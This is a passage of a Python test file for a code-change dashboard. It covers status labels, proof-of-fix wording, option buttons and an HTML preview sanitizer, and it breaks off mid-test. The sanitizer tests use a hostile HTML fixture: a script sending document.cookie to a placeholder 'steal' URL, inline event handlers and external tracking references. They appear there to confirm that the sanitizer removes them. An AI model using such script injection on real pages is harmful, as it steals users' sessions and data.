"""Dashboard presentation and preview safety, without Streamlit: status, wording, summaries, sanitizing."""
from datetime import datetime, timezone
import json
from pathlib import Path
import tempfile
import unittest
from unittest.mock import patch

from rockflow import attachments, items
from rockflow.dashboard import view as V
from rockflow.dashboard.preview import CSP, preview_frame, safe_preview
from rockflow.verification import PROOF_REASON_CODES
from rockflow.workspace import STATUS_LABELS, task_status

from synthetic_png import png


def check(code=0, run=4, skipped=0, error=""):
    return {"name": "regression", "kind": "behavioral", "code": code, "tests_run": run, "tests_skipped": skipped,
            "error": error, "output": "", "evidence_error": ""}


def ready_run(**changes):
    run = {"id": "20261130-100000-aaaaaaaaaa", "kind": "change", "status": "ready", "base": "a" * 40,
           "commit": "b" * 40, "branch": "rockflow/20261130-100000-aaaaaaaaaa", "verification": "behavioral",
           "request": "Fix the crash", "answers": [],
           "plan": {"summary": "Guard the division.", "steps": ["Guard it."], "paths": ["a.py"], "checks": []},
           "selected_checks": [{"name": "regression", "purpose": "Run the suite."}],
           "attempts": [{"number": 1, "summary": "Guard the division",
                         "checks": [dict(check(run=5, skipped=1), test_counts={"passed": 4, "skipped": 1})],
                         "review": {"verdict": "pass", "summary": "Correct. One caveat: zero is untested.", "findings": []}}],
           "proof_of_fix": {"status": "demonstrated", "category": "bug_fix", "reason_code": "fail_before_pass_after",
                            "fail_to_pass": ["t.py::A.test_x"], "pass_on_both": []}}
    run.update(changes)
    return run


def turn_view(run=None, **turn):
    record = {"status": "dispatched", "message": "Fix the crash", "answers": [], "run": (run or {}).get("id")}
    record.update(turn)
    return {"turn": record, "run": run, "earlier": [], "settings_changed": False, "directory": None,
            "run_directory": None}


DIFF = ("diff --git a/a.py b/a.py\nindex 1..2 100644\n--- a/a.py\n+++ b/a.py\n@@ -1 +1,2 @@\n-x\n+y\n+z\n"
        "diff --git a/t.py b/t.py\nnew file mode 100644\n--- /dev/null\n+++ b/t.py\n@@ -0,0 +1 @@\n+test\n")


class StatusTests(unittest.TestCase):
    def test_each_record_state_has_one_plain_status(self):
        blocked_review = ready_run(status="blocked", failure_category="budget")
        blocked_review["attempts"][0]["review"] = {"verdict": "block", "summary": "No.", "findings": [{"path": "a.py", "issue": "x"}]}
        cases = [
            (turn_view(ready_run(status="needs_input", question="Count leftovers?")), "needs_answer"),
            (turn_view(None, status="route_question", question="Which option?"), "needs_answer"),
            (turn_view(blocked_review), "review_blocked"),
            (turn_view(ready_run(status="blocked", failure_category="rate_limit", retry_at="2026-11-30T15:20:00+00:00")), "stopped"),
            (turn_view(ready_run(status="blocked", failure_category="model", error="Adapter failed")), "stopped"),
            (turn_view(ready_run(status="interrupted")), "stopped"),
            (turn_view(ready_run(status="finalizing")), "stopped"),
            (turn_view(ready_run()), "ready"),
            (turn_view(ready_run(acceptance={"status": "accepted", "branch": "refs/heads/main", "commit": "b" * 40,
                                             "time": "2026-11-30T10:00:00+00:00", "previous": "a" * 40})), "accepted"),
            (turn_view(ready_run(status="analyzed", kind="analysis")), "answered"),
            (turn_view(ready_run(status="no_change", summary="Already sorted.")), "no_change"),
            (turn_view(None, status="select_project"), "stopped"),
            (turn_view(None, status="handoff_stopped", error="The source revision changed."), "stopped"),
            (turn_view(None, status="routing", error="intake returned invalid responses"), "stopped"),
        ]
        for view, key in cases:
            with self.subTest(key=key, status=(view["run"] or view["turn"]).get("status")):
                status = task_status(view)
                self.assertEqual(status["key"], key)
                self.assertEqual(status["label"], STATUS_LABELS[key])
        self.assertTrue(task_status(cases[2][0])["continuable"])
        self.assertIn("15:20", task_status(cases[3][0])["detail"])
        self.assertEqual(task_status(cases[0][0])["question"], "Count leftovers?")

    def test_eligibility_turns_a_ready_candidate_into_an_explained_block(self):
        view = turn_view(ready_run())
        moved = task_status(view, eligibility={"eligible": False, "state": "target_moved", "target": "main",
                                               "reason": "Destination branch diverged from the reviewed base"})
        self.assertEqual((moved["key"], moved.get("blocked")), ("ready", True))
        self.assertIn("main has moved", moved["detail"])
        accepted = task_status(view, eligibility={"eligible": False, "state": "accepted", "reason": "Already accepted"})
        self.assertEqual(accepted["key"], "accepted")

    def test_changed_settings_are_explained(self):
        view = dict(turn_view(ready_run()), settings_changed=True)
        status = task_status(view)
        self.assertEqual(status["key"], "stopped")
        self.assertIn("earlier settings", status["detail"])

    def test_live_stage_follows_the_newest_recorded_event(self):
        with tempfile.TemporaryDirectory() as tmp:
            run_dir = Path(tmp)
            view = dict(turn_view(ready_run(status="running", attempts=[])), run_directory=run_dir)
            for event, key in ((dict(stage="model_call", role="plan"), "investigating"),
                               (dict(stage="model_call", role="implement"), "implementing"),
                               (dict(stage="check_start", name="regression"), "checking"),
                               (dict(stage="model_call", role="review"), "checking")):
                with (run_dir / "events.jsonl").open("a") as stream:
                    stream.write(json.dumps(event) + "\n")
                with self.subTest(event=event):
                    status = task_status(view, live=True)
                    self.assertEqual((status["key"], status["live"]), (key, True))
            with (run_dir / "events.jsonl").open("a") as stream:
                stream.write('{"stage": "model_ca')  # A line still being written is ignored.
            self.assertEqual(task_status(view, live=True)["key"], "checking")

    def test_elapsed_belongs_to_the_current_model_call(self):
        with tempfile.TemporaryDirectory() as tmp:
            view = dict(turn_view(ready_run(kind="analysis", status="running")), run_directory=Path(tmp))

            def record(stage, **fields):
                with (Path(tmp) / "events.jsonl").open("a") as stream:
                    stream.write(json.dumps(dict(stage=stage, role="analysis", **fields)) + "\n")
                return task_status(view, live=True)["detail"]

            with patch("rockflow.workspace.datetime", wraps=datetime) as clock:
                clock.now.return_value = datetime(2026, 1, 1, 0, 0, 30, tzinfo=timezone.utc)
                self.assertEqual(record("model_call", time="2026-01-01T00:00:10+00:00"),
                                 "Waiting on the model · 20s elapsed")
                self.assertEqual(record("temporary_failure", operation="model", will_retry=True, error="timed out"),
                                 "Retrying after a timeout")
                self.assertEqual(record("model_call", time="2026-01-01T00:00:27+00:00"),
                                 "Retrying after a timeout · 3s elapsed")
                self.assertNotIn("elapsed", record("model_transport", category="ok"))
                self.assertEqual(record("inspection"), "Reading locally")
                self.assertEqual(record("model_call", time="unavailable"), "Waiting on the model")
                self.assertNotIn("Retrying", record("temporary_failure", operation="model", will_retry=False,
                                                   error="timed out"))
                self.assertNotIn("Retrying", record("temporary_failure", operation="inspection", will_retry=True,
                                                   error="Git read timed out"))


class WordingTests(unittest.TestCase):
    def test_proof_wording_comes_from_status_category_and_code_only(self):
        demonstrated = V.proof_copy(ready_run())
        self.assertEqual(demonstrated[:2], ("Fix demonstrated", "green"))
        feature = V.proof_copy(ready_run(proof_of_fix={"status": "not_applicable", "category": "new_feature",
                                                       "reason_code": "new_feature", "fail_to_pass": [], "pass_on_both": []}))
        self.assertEqual(feature[:2], ("No before/after test expected", "gray"))
        self.assertIn("new behavior", feature[2])
        refactor = V.proof_copy(ready_run(proof_of_fix={
            "status": "not_applicable", "category": "refactor", "reason_code": "behavior_preserving_refactor",
            "fail_to_pass": [], "pass_on_both": [],
            "regression": [{"check": "regression", "baseline": {"code": 0, "tests_run": 38}, "candidate": {"code": 0, "tests_run": 38}}]}))
        self.assertIn("38 before, 38 after", refactor[2])
        sentences = set()
        for code in PROOF_REASON_CODES:
            run = ready_run(proof_of_fix={"status": "not_demonstrated", "category": "bug_fix", "reason_code": code,
                                          "fail_to_pass": [], "pass_on_both": [], "reason": "IGNORED WORDING"})
            label, tone, sentence = V.proof_copy(run)
            if code in ("fail_before_pass_after", "new_feature", "behavior_preserving_refactor"):
                continue
            self.assertEqual((label, tone), ("Not demonstrated", "orange"))
            self.assertNotIn("IGNORED", sentence)
            sentences.add(sentence)
        self.assertEqual(len(sentences), len(PROOF_REASON_CODES) - 3)  # Each unproven reason reads differently.

    def test_historical_proof_without_a_code_gets_generic_wording(self):
        old = ready_run(proof_of_fix={"status": "not_demonstrated", "fail_to_pass": [], "pass_on_both": [],
                                      "reason": "Changed tests raised errors on the baseline instead of failing an assertion"})
        label, _, sentence = V.proof_copy(old)
        self.assertEqual(label, "Not demonstrated")
        self.assertIn("No test was seen failing", sentence)  # Not inferred from the reason text.
        self.assertIsNone(V.proof_copy(ready_run(proof_of_fix=None)))

    def test_features_and_refactors_are_never_worded_as_bug_fixes(self):
        def copy(status, category, code):
            return V.proof_copy(ready_run(proof_of_fix={"status": status, "category": category, "reason_code": code,
                                                        "fail_to_pass": ["t.py::A.test_x"] if status == "demonstrated"
                                                        else [], "pass_on_both": []}))
        self.assertEqual(copy("demonstrated", "new_feature", "fail_before_pass_after")[:2],
                         ("New behavior demonstrated", "green"))
        self.assertEqual(copy("not_demonstrated", "new_feature", "no_changed_tests")[:2],
                         ("New behavior not demonstrated", "orange"))
        changed = copy("demonstrated", "refactor", "fail_before_pass_after")
        self.assertEqual(changed[:2], ("Behavior changed", "orange"))  # Asked to keep behavior; it changed.
        self.assertEqual(copy("not_demonstrated", "bug_fix", "no_changed_tests")[:2], ("Not demonstrated", "orange"))
        feature = ready_run(proof_of_fix={"status": "not_demonstrated", "category": "new_feature",
                                          "reason_code": "no_changed_tests", "fail_to_pass": [], "pass_on_both": []})
        gaps = [c for c in V.caveats(feature) if "test skipped" not in c]
        self.assertEqual(len(gaps), 1)
        self.assertTrue(gaps[0].startswith("No before/after test shows the new behavior."), gaps)
        self.assertNotIn("fix", gaps[0].lower())

    def test_the_conversation_gets_one_line_each_and_a_pointer_to_caveats(self):
        run = ready_run()
        self.assertEqual(V.evidence_lines(run), [("Checks", "4 passed, 1 skipped", None),
                                                 ("Review", "Passed", None), ("Proof", "Fix demonstrated", "green")])
        self.assertEqual(V.caveat_hint(run), "1 thing worth knowing in Details")  # The skipped test.
        clean = ready_run(attempts=[dict(ready_run()["attempts"][0], checks=[check()])])
        self.assertEqual(V.caveat_hint(clean), "")
        self.assertNotIn("zero is untested", str(V.evidence_lines(run)))  # The reviewer's note stays in Details.
        self.assertIn("zero is untested", dict((r[0], r[2]) for r in V.summary_rows(
            dict(turn_view(run), status={"key": "ready"}), DIFF))["review"])

    def test_check_counts_keep_recorded_outcomes_separate_from_unknown_outcomes(self):
        counted = dict(check(run=None), test_counts={"passed": 2, "skipped": 1})
        legacy = check(run=5)
        partial = dict(check(run=6, skipped=1), test_counts={"skipped": 1})
        for rows, expected in (
            ([counted], "2 passed, 1 skipped"),
            ([legacy], "5 tests run"),
            ([partial], "1 skipped · 6 tests run"),
            ([counted, legacy], "2 passed, 1 skipped · 5 tests run"),
        ):
            with self.subTest(rows=rows):
                self.assertEqual(V.checks_summary({"attempts": [{"checks": rows}]}), expected)

    def test_explanation_only_questions_are_recognized_from_their_wording(self):
        def asked(message):
            return V.read_only(turn_view({"request": message}, message=message))
        for message in ("Analysis only. Trace how blockers are shown.", "Read-only: how are totals rounded?",
                        "Explain how the planner picks dinners. Don't change anything.",
                        "Just explain the export flow", "How are totals rounded? Do not implement anything.",
                        "Walk me through checkout without changing anything"):
            with self.subTest(message):
                self.assertTrue(asked(message))
        for message in ("How could I scale a recipe? Give me three options.", "Which of these is safest to change?",
                        "Don't change the API, but make saving faster."):
            with self.subTest(message):
                self.assertFalse(asked(message))

    def test_caveats_come_from_structured_fields(self):
        run = ready_run(proof_of_fix={"status": "not_demonstrated", "category": "bug_fix", "reason_code": "baseline_errors",
                                      "fail_to_pass": [], "pass_on_both": [], "warnings": ["Requested as behavior-preserving"]},
                        verification="static_only")
        found = V.caveats(run)
        self.assertTrue(any(c.startswith("Proof of fix is not demonstrated") for c in found))
        self.assertIn("1 test skipped in regression.", found)
        self.assertIn("Behavior is unverified: no behavioral check ran.", found)
        self.assertIn("Requested as behavior-preserving", found)
        self.assertEqual(V.reviewer_note(run), "Correct. One caveat: zero is untested.")

    def test_summary_rows_follow_the_approved_order(self):
        view = dict(turn_view(ready_run()), status={"key": "ready"})
        rows = V.summary_rows(view, DIFF, {"eligible": True, "state": "ready"})
        self.assertEqual([name for _, name, _ in rows], ["Plan", "Changes", "Checks", "Review", "Proof", "Decision"])
        text = dict((name, value) for _, name, value in rows)
        self.assertEqual(text["Changes"], "2 files, +3 −1: a.py, t.py")
        self.assertIn("4 passed, 1 skipped", text["Checks"])
        self.assertIn("1 thing worth knowing", text["Decision"])
        moved = V.summary_rows(view, DIFF, {"eligible": False, "state": "target_moved",
                                            "reason": "Destination branch diverged from the reviewed base"})
        self.assertIn("diverged", moved[-1][2])
        analysis = ready_run(status="analyzed", kind="analysis", analysis={
            "summary": "s", "findings": [{"claim": "c", "evidence": ["a.py"], "qualification": "q"}],
            "recommendation": "r", "alternatives": ["a", "b"], "tradeoffs": [], "open_questions": [], "verification": "v"})
        rows = V.summary_rows(dict(turn_view(analysis), status={"key": "answered"}), "", None)
        self.assertEqual([name for _, name, _ in rows[:2]], ["Findings", "Options"])
        self.assertIn("3 options", rows[1][2])

    def test_guidance_note_is_friendly_and_the_registry_name_stays_in_the_record(self):
        chosen = [{"id": "methodology-review", "revision": 2, "role": "primary"}]
        guided = ready_run(status="analyzed", kind="analysis", guidance=["methodology-review"],
                           guidance_selection={"source": "automatic", "selected": chosen, "suffix_bytes": 3980})
        self.assertEqual(V.guidance_note(guided), "Methodology review · selected automatically")
        for source, words in (("keyword", "selected from the wording of your request"), ("explicit_user", "as you asked"),
                              ("trusted_host", "set by the application"), ("unrecorded", "")):
            with self.subTest(source):
                run = dict(guided, guidance_selection={"source": source, "selected": chosen})
                self.assertEqual(V.guidance_note(run), "Methodology review" + (" · " + words if words else ""))
        # A record Step 1 wrote has the name only. A name the registry no longer has is shown as recorded.
        self.assertEqual(V.guidance_note(ready_run(guidance=["methodology-review"])), "Methodology review")
        self.assertEqual(V.guidance_note(ready_run(guidance="methodology-review")), "Methodology review")
        self.assertEqual(V.guidance_note(ready_run(guidance=["retired-text"])), "retired-text")
        second = chosen + [{"id": "second-check", "revision": 1, "role": "complementary"}]
        self.assertEqual(V.guidance_note(dict(guided, guidance_selection={"source": "trusted_host", "selected": second})),
                         "Methodology review with second-check as a second check · set by the application")
        # Ordinary analysis is worth saying only when someone asked for it.
        self.assertEqual(V.guidance_note(ready_run(guidance_selection={"source": "explicit_user", "selected": []})),
                         "Ordinary analysis · as you asked")
        for run in (ready_run(), ready_run(guidance=[]), ready_run(guidance=7), {}, None,
                    ready_run(guidance_selection={"source": "automatic", "selected": []}),
                    ready_run(guidance_selection={"source": "pending"})):
            with self.subTest(run=run):
                self.assertEqual(V.guidance_note(run), "")
        details = V.engine_details(dict(guided, guidance_selection={
            "source": "automatic", "selected": chosen, "suffix_bytes": 3980,
            "selector": {"outcome": "decided", "calls": 1, "elapsed_seconds": 0.4}}))
        self.assertEqual(details, ["Guidance: methodology-review, revision 2 (selected automatically), 3,980 bytes of instructions",
                                   "Guidance selector: decided, 1 call(s), 0.40 s"])
        self.assertEqual(V.engine_details(ready_run()), [])

    # An answer as the engine publishes it: three options and three open questions, read from a.py.
    OPTIONS = (("Run Experiment 1", "Run Experiment 1 on last month's export.", "prepare_evaluation", ["It takes a month."]),
               ("Add a check", "Add a check for a blank status in a.py.", "implement_change", ["One more branch."]),
               ("Clarify coded", "Clarify what coded means.", "discuss_or_clarify", []))
    OPEN = (("Experiment 1: Does it matter? Compare both.", "experiment"),
            ("The export is not in the repository; supply it.", "evidence"), ("Who decides?", "question"))

    def answered(self, message="How should saving work?", intents=None, blockers=(), basis="observed", findings=None,
                 support=(1,)):
        findings = findings or [{"claim": "c", "basis": basis, "evidence": ["a.py"], "qualification": "q"}]
        options = []
        for (title, description, intent, tradeoffs), chosen in zip(self.OPTIONS, intents or [o[2] for o in self.OPTIONS]):
            option = {"title": title, "description": description, "intent": chosen, "support": [1],
                      "tradeoffs": tradeoffs, "blockers": []}
            if chosen == "implement_change":
                option.update(blockers=[dict(b) for b in blockers], support=list(support),
                              targets=[{"path": "a.py", "operation": "modify", "change": "Check for a blank status."}],
                              verification=[{"expectation": "A blank status is reported.", "required": True},
                                            {"expectation": "The browser check passes.", "required": False,
                                             "condition": "Skipped without a browser."}])
            options.append(option)
        reply = {"contract_version": items.CONTRACT, "summary": "s", "findings": findings, "items": options,
                 "open_questions": [{"text": text, "kind": kind} for text, kind in self.OPEN],
                 "verification": "Run Experiment 1 first."}
        key = "20261130-100000-aaaaaaaaaa"
        scope = items.Scope({"a.py": "100644"}, ("*",), ("*.py",), (), set(), (), set(), {"a.py"})
        snapshot = items.publish(items.parse(reply, {"a.py"}), scope, run=key, project="sample",
                                 source_commit="a" * 40, origin={"conversation": "cv-1", "turn": "t-1"}, request=message)
        state = ready_run(status="analyzed", kind="analysis", request=message, analysis_contract_version=items.CONTRACT,
                          published=snapshot, analysis=items.project(snapshot), next_actions=items.next_actions(snapshot))
        return dict(turn_view(state, message=message), status={"key": "answered"})

    def older(self, message="How should saving work?"):
        """A record made before published options: the older shape, with or without recorded kinds."""
        analysis = {"summary": "s", "findings": [{"claim": "Observed: c", "evidence": ["a.py"], "qualification": "q"}],
                    "recommendation": "Run Experiment 1 on last month's export.",
                    "alternatives": ["Add a check for a blank status in a.py.", "Clarify what coded means."],
                    "tradeoffs": ["It takes a month.", "One more branch."],
                    "open_questions": [text for text, _ in self.OPEN], "verification": "Run Experiment 1 first."}
        state = ready_run(status="analyzed", kind="analysis", request=message, analysis=analysis)
        return dict(turn_view(state, message=message), status={"key": "answered"})

    def test_each_option_gets_the_one_action_its_published_item_allows(self):
        view = self.answered()
        snapshot = view["run"]["published"]
        items_shown = V.option_actions(view)
        self.assertEqual([(item["number"], item["kind"], item["tag"], item["button"], item["message"])
                          for item in items_shown], [
            (1, "prepare_evaluation", "evaluation", "Plan this evaluation",
             "Analysis only. Prepare an evaluation plan for option 1 of your last answer."),
            (2, "implement_change", "", "Implement option 2", "Implement recommendation 2"),
            (3, "discuss_or_clarify", "for discussion", None, None)])
        # Every field comes from the published item that display number maps to.
        self.assertEqual([item["item_id"] for item in items_shown], [entry["item"] for entry in snapshot["display"]])
        self.assertEqual([item["tradeoff"] for item in items_shown], ["It takes a month.", "One more branch.", None])
        self.assertEqual(items_shown[1]["verification"], ["Required: A blank status is reported.",
                                                         "Optional: The browser check passes. (Skipped without a browser.)"])
        self.assertEqual((items_shown[1]["qualifications"], items_shown[1]["targets"]), (["Finding 1: q"], ["a.py"]))
        # The button carries the binding of the item it shows, resolved through the display map.
        selection = items_shown[1]["selection"]
        self.assertEqual((selection["item_id"], selection["display_number"], selection["origin"], selection["digest"]),
                         (snapshot["display"][1]["item"], 2, "button", snapshot["digest"]))
        self.assertIs(items.resolve(snapshot, selection), items.by_id(snapshot, selection["item_id"]))
        self.assertEqual([item["selection"] for item in items_shown if item["kind"] != "implement_change"], [None, None])
        self.assertTrue(V.offers_change(view))
        self.assertEqual(V.options_hint(view, items_shown), "An option without a button is not offered as a code "
                                                            "change: it reads as something to discuss or to find evidence for.")
        self.assertEqual([(item["tag"], item["button"]) for item in V.open_items(view)],
                         [("experiment", "Plan Experiment 1"), ("evidence needed", None), ("question", None)])
        self.assertEqual(V.open_items(view)[0]["message"],
                         "Analysis only. Turn Experiment 1 of your last answer into a concrete evaluation plan.")
        details = V.engine_details(view["run"])
        self.assertIn("Option kinds (published): 1 prepare_evaluation, 2 implement_change, 3 discuss_or_clarify", details)
        self.assertIn(f"Option 2: item {snapshot['display'][1]['item']}", details)
        # The record decides: a change proposed as a discussion is offered as one, whatever its wording says.
        held = self.answered(intents=["discuss_or_clarify"] * 3)
        self.assertEqual([item["button"] for item in V.option_actions(held)], [None, None, None])
        self.assertFalse(V.offers_change(held))

    def test_a_change_held_back_says_why_and_offers_no_implementation(self):
        view = self.answered(blockers=[{"type": "product_decision", "explanation": "Who owns the status list?"}])
        shown = V.option_actions(view)[1]
        self.assertEqual((shown["kind"], shown["proposed"], shown["status"], shown["tag"], shown["button"]),
                         ("discuss_or_clarify", "implement_change", "suppressed", "held back", None))
        self.assertEqual(shown["reason"], "it waits on an unresolved product decision")
        self.assertFalse(V.offers_change(view))
        self.assertNotIn("Implement recommendation", V.options_hint(view, V.option_actions(view)))
        self.assertIn("held back", V.options_hint(view, V.option_actions(view)))

    def test_an_explanation_only_turn_offers_no_change_but_a_plan_stays_read_only(self):
        for message in ("Analysis only. How should saving work?", "Propose how saving should work. Do not implement yet.",
                        "Propose how saving should work. No implementation yet.",
                        "How should saving work? Don't change anything."):
            with self.subTest(message):
                view = self.answered(message)
                self.assertTrue(view["run"]["published"]["presentation"]["implementation_held"])
                items_shown = V.option_actions(view)
                self.assertEqual([(item["tag"], item["button"]) for item in items_shown],
                                 [("evaluation", "Plan this evaluation"), ("code change", None), ("for discussion", None)])
                self.assertFalse(V.offers_change(view))
                self.assertTrue(V.options_hint(view, items_shown).startswith(
                    "This was an explanation only, so nothing here changes the code."))
                self.assertIn("“Implement recommendation 2”", V.options_hint(view, items_shown))
                # Never an option that is not there, nor one that is an evaluation rather than a change.
                self.assertEqual(V.options_hint(view, items_shown[:1]),
                                 "This was an explanation only, so nothing here changes the code.")
                self.assertTrue(all(item["message"].startswith("Analysis only.") for item in items_shown if item["message"]))

    def test_the_hint_never_suggests_a_hand_off_that_would_be_refused(self):
        def hint(view):
            return V.options_hint(view, V.option_actions(view))

        for message in ("How should saving work?", "Analysis only. How should saving work?"):
            with self.subTest(message):
                view = self.answered(message, basis="assumed")
                self.assertEqual(hint(view), "Every finding in this answer is an assumption, so RockFlow will not "
                                             "start a change from it. Ask what evidence would support one, or describe the "
                                             "change you want directly.")
                self.assertEqual([item["button"] for item in V.option_actions(view)][1], None)
        # With mixed findings an option resting only on the assumption is held back, and never the example.
        findings = [{"claim": "c", "basis": "observed", "evidence": ["a.py"], "qualification": "q"},
                    {"claim": "Every response appears once.", "basis": "assumed", "evidence": ["a.py"], "qualification": "q"}]
        view = self.answered(findings=findings, support=(2,))
        shown = V.option_actions(view)
        self.assertEqual([(item["kind"], item["status"], item["button"]) for item in shown],
                         [("prepare_evaluation", "valid", "Plan this evaluation"),
                          ("discuss_or_clarify", "suppressed", None), ("discuss_or_clarify", "valid", None)])
        self.assertEqual(shown[1]["reason"], items.REASONS["assumption_only_support"])
        self.assertNotIn("Implement recommendation", hint(view))

    def test_no_implementation_hint_when_no_option_is_a_change(self):
        """Live: an answer of evaluations, evidence to collect and discussions still said "Implement recommendation 2"."""
        intents = ["prepare_evaluation", "collect_evidence", "discuss_or_clarify"]
        for message in ("Analysis only. How should saving work?", "How should saving work?"):
            with self.subTest(message):
                view = self.answered(message, intents=intents)
                items_shown = V.option_actions(view)
                self.assertNotIn("Implement", V.options_hint(view, items_shown))
                self.assertFalse(V.offers_change(view))
                self.assertEqual([item["button"] for item in items_shown], ["Plan this evaluation", None, None])
                self.assertTrue(items_shown[0]["message"].startswith("Analysis only."))
        # An eligible change in a read-only turn is still named, and only that one.
        view = self.answered("Analysis only. How should saving work?")
        hint = V.options_hint(view, V.option_actions(view))
        self.assertIn("“Implement recommendation 2”", hint)
        self.assertEqual(hint.count("Implement recommendation"), 1)

    def test_an_answer_from_before_published_options_offers_a_refresh_not_implement(self):
        for kinds in (None, {"options": ["prepare_evaluation", "implement_change", "discuss_or_clarify"],
                             "open_questions": ["prepare_evaluation", "collect_evidence", "discuss_or_clarify"]}):
            with self.subTest(recorded=bool(kinds)):
                view = self.older()
                if kinds:
                    view["run"]["next_actions"] = kinds
                shown = V.option_actions(view)
                # Shown as recorded, read conservatively, and never offered as a change the engine would refuse.
                self.assertEqual([item["kind"] for item in shown],
                                 ["prepare_evaluation", "implement_change", "discuss_or_clarify"])
                self.assertEqual([item["button"] for item in shown], ["Plan this evaluation", None, None])
                self.assertTrue(V.needs_refresh(view))
                self.assertFalse(V.offers_change(view))
                self.assertEqual(V.options_hint(view, shown), V.REFRESH_HINT)
                self.assertIn("before published options", V.engine_details(view["run"])[0])
        self.assertFalse(V.needs_refresh(self.answered()))

    def test_a_damaged_published_answer_is_not_shown_or_offered(self):
        for damage in ("summary", "projection", "display"):
            with self.subTest(damage):
                view = self.answered()
                run = view["run"]
                if damage == "summary":
                    run["published"]["items"][2]["effective_action"] = "implement_change"
                elif damage == "projection":
                    run["next_actions"]["options"][2] = "implement_change"
                else:
                    run["published"]["display"].reverse()
                self.assertEqual(V.option_actions(view), [])
                self.assertEqual(V.open_items(view), [])
                self.assertFalse(V.offers_change(view))
                self.assertIn("damaged or incomplete", V.answer_problem(view))
                self.assertEqual(V.options_hint(view, []), V.answer_problem(view))
                self.assertFalse(V.needs_refresh(view))  # Never read as an older record.
                self.assertEqual(V.summary_rows(view, "", None)[0][:2], ("answer", "Answer"))
                self.assertEqual(V.engine_details(run)[-1], "Published answer: damaged, not shown")

    def test_a_damaged_record_is_shown_as_far_as_it_can_be(self):
        run = ready_run(status="analyzed", kind="analysis", guidance=["methodology-review"],
                        guidance_selection={"source": ["automatic"], "selected": [{"id": "methodology-review", "revision": 2}]},
                        follow_up={"anchor": "20261130-090000-bbbbbbbbbb", "sources": None, "omitted": 4,
                                   "focus": {"run": "x", "items": None}})
        self.assertEqual(V.guidance_note(run), "Methodology review")
        self.assertEqual(V.engine_details(run), ["Guidance: methodology-review, revision 2"])
        self.assertEqual(V.follow_up_note(run), "Follows up on analysis 20261130-090000-bbbbbbbbbb.")

    def test_follow_up_note_says_what_was_continued_and_whether_the_source_changed(self):
        key = "20261130-090000-bbbbbbbbbb"
        link = {"anchor": key, "focus": {"run": key, "items": [{"kind": "finding", "number": 3}]}, "source_changed": False,
                "sources": [{"run": key, "commit": "c" * 40, "changed_files": []}]}
        same = ready_run(status="analyzed", kind="analysis", follow_up=link)
        self.assertEqual(V.follow_up_note(same), f"Follows up on finding 3 of analysis {key}, read at cccccccccccc.")
        self.assertFalse(V.source_changed(same))
        moved = ready_run(status="analyzed", kind="analysis", follow_up=dict(
            link, source_changed=True, reread=["a.py"], sources=[{"run": key, "commit": "c" * 40, "changed_files": ["a.py"]}]))
        self.assertTrue(V.source_changed(moved))
        self.assertIn("The source has changed since. Cited files that changed: a.py (read again).", V.follow_up_note(moved))
        for run in (ready_run(), ready_run(follow_up=None), ready_run(follow_up="x"), {}, None):
            with self.subTest(run=run):
                self.assertEqual((V.follow_up_note(run), V.source_changed(run)), ("", False))

    def test_model_used_reads_the_record_or_falls_back(self):
        selected = ready_run(model_selection={"mode": "automatic", "purpose": "changes", "name": "Birch",
                                              "api_type": "dialogue-v2", "deployment": "birch-std-r4"})
        self.assertEqual(V.model_used(turn_view(selected)), "Birch (Automatic)")
        self.assertEqual(V.model_used(turn_view(ready_run(model="project adapter"))), "project adapter")
        self.assertEqual(V.model_used(turn_view(None)), "Project default")


class PreviewSafetyTests(unittest.TestCase):
    HOSTILE = """<!doctype html><html><head><meta http-equiv="refresh" content="0;url=https://example.invalid/">
<base href="https://example.invalid/"><link rel="stylesheet" href="https://example.invalid/a.css">
<link rel="dns-prefetch" href="//example.invalid"><title>T</title>
<style>@import url("https://example.invalid/b.css"); body{background:url(https://example.invalid/x.png);color:#123}</style>
<script>fetch('https://example.invalid/steal?'+document.cookie)</script></head>
<body onload="alert(1)"><h1 style="background:url('https://example.invalid/y.png')">Card</h1>
<img src="https://example.invalid/track.png" srcset="https://example.invalid/2x.png 2x" alt="pic">
<img src="data:image/png;base64,iVBORw0KGgo=" alt="ok">
<a href="https://example.invalid/go" target="_top" ping="https://example.invalid/p">Leave</a><a href="#steps">Steps</a>
<form action="https://example.invalid/post"><input name="q"><button formaction="https://example.invalid/x">Go</button></form>
<iframe src="https://example.invalid/frame"></iframe><object data="x.swf"></object><svg><use xlink:href="https://example.invalid/s.svg#a"/></svg>
<noscript><img src="https://example.invalid/n.png"></noscript><p onclick="steal()">Prep &amp; cook: 15 min</p></body></html>"""

    def test_scripts_handlers_and_every_external_reference_are_removed(self):
        safe = safe_preview(self.HOSTILE)
        lowered = safe.lower()
        for forbidden in ("<script", "onload", "onclick", "example.invalid", "<link", "<base", "refresh",
                          "<iframe", "<object", "@import", "<noscript", "formaction", "ping=", "srcset", "target="):
            with self.subTest(forbidden):
                self.assertNotIn(forbidden, lowered)
        self.assertIn('src="data:image/png;base64,iVBORw0KGgo="', safe)
        self.assertIn('href="#steps"', safe)
        self.assertIn("<h1", safe)
        self.assertIn("Prep &amp; cook: 15 min", safe)
        self.assertIn("color:#123", safe)

    def test_policy_is_first_and_the_frame_is_fully_sandboxed(self):
        safe = safe_preview("<p>Card</p>")
        self.assertTrue(safe.startswith('<!doctype html><html><head><meta charset="utf-8">'
                                        f'<meta http-equiv="Content-Security-Policy" content="{CSP}">'))
        for directive in ("default-src 'none'", "form-action 'none'", "img-src data:"):
            self.assertIn(directive, CSP)
        frame = preview_frame("<p>one</p>\n<p>two</p>", title="a.html")
        self.assertIn('sandbox=""', frame)
        self.assertNotIn("allow-", frame)
        self.assertNotIn("\n", frame)  # One line, so markdown keeps the iframe tag whole.
        self.assertIn("&lt;p&gt;one&lt;/p&gt;&#10;&lt;p&gt;two&lt;/p&gt;", frame)


class Upload:
    """What Streamlit hands the dashboard for a chosen file. RockFlow reads its size and bytes, never its name."""

    def __init__(self, data):
        self.data, self.size, self.reads = data, len(data), 0

    @property
    def name(self):
        raise AssertionError("The name of an uploaded file must never be read.")

    def getvalue(self):
        self.reads += 1
        return self.data


class ScreenshotComposerTests(unittest.TestCase):
    """What one press of send does when the attach control is closed, open without a PNG, and open with one."""

    PNG = png(text="PRIVATE_FIXTURE_MARKER")

    def test_with_the_control_closed_the_message_goes_as_text(self):
        self.assertEqual(V.composer_submission("Fix the crash", False, None), ("Fix the crash", None, ""))
        # A file left in a control that was closed is not sent: closing it is the operator's remove.
        left = Upload(self.PNG)
        self.assertEqual(V.composer_submission("Fix the crash", False, left), ("Fix the crash", None, ""))
        self.assertEqual(left.reads, 0)
        for empty in ("", "   ", None):
